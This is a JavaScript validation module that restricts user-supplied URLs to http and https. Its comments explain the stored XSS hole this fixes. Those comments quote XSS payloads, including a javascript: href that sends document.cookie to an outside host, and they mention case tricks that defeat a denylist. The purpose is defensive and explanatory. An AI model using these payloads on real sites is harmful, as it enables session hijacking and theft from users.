import { z } from 'zod';

/**
 * ==========================================================================
 *  USER-SUPPLIED URLs  (Phase N12 / N13)
 * ==========================================================================
 *
 * THE BUG THIS EXISTS TO FIX
 * --------------------------
 * `z.string().url()` does not mean "a web address". It means "something
 * `new URL()` can parse", and `new URL()` parses far more than http:
 *
 *     z.string().url().safeParse('javascript:alert(1)')                  ACCEPTED
 *     z.string().url().safeParse('data:text/html,<script>…</script>')    ACCEPTED
 *     z.string().url().safeParse('vbscript:msgbox(1)')                   ACCEPTED
 *
 * Measured, not assumed — those three lines are the actual result against the
 * version of Zod this project pins.
 *
 * Two fields took a URL from one user and rendered it as an `href` to another:
 *
 *   Shipment.trackingUrl   written by a SELLER, rendered to the BUYER as
 *                          "Open the carrier's tracking page"
 *   AffiliateProfile.website  written by an AFFILIATE, rendered to an ADMIN
 *
 * A seller setting `trackingUrl` to `javascript:fetch('https://…?c='+document.cookie)`
 * gets that link rendered into the buyer's order page. It is a stored
 * cross-site scripting vector with a delivery mechanism built in: the buyer is
 * told to click it, by the platform, as part of a legitimate flow.
 *
 * `target="_blank" rel="noopener noreferrer"` does not help. Those attributes
 * govern the window relationship for a navigation; a `javascript:` href is not
 * a navigation, it is script execution in the current document.
 *
 * ---------------------------------------------------------------------------
 * AN ALLOWLIST, NOT A DENYLIST
 * ---------------------------------------------------------------------------
 * The rule is "the scheme must be http or https", not "the scheme must not be
 * javascript". Denylists lose: `vbscript:`, `data:`, `blob:`, `filesystem:`,
 * and whatever a future browser adds are each a separate thing to remember,
 * and `JaVaScRiPt:` defeats a naive comparison. There are exactly two schemes a
 * marketplace has any reason to store, so they are the two that are named.
 *
 * Parsed rather than pattern-matched. `new URL()` performs the same
 * normalisation the browser will — case folding the scheme, resolving the
 * authority — so this decides on the value the browser would act on rather than
 * on the text as typed.
 */

const SAFE_PROTOCOLS = new Set(['http:', 'https:']);

/**
 * A URL safe to store and later render as a link.
 *
 * @param {number} [max=500] maximum length
 */
export const httpUrl = (max = 500) =>
  z
    .string()
    .trim()
    .max(max)
    .refine(
      (value) => {
        try {
          return SAFE_PROTOCOLS.has(new URL(value).protocol);
        } catch {
          return false;
        }
      },
      { message: 'Must be a valid http:// or https:// URL' },
    );

/** True when a stored value is safe to hand to an `href`. Exported for tests. */
export function isSafeHttpUrl(value) {
  if (typeof value !== 'string') return false;
  try {
    return SAFE_PROTOCOLS.has(new URL(value.trim()).protocol);
  } catch {
    return false;
  }
}

export default httpUrl;
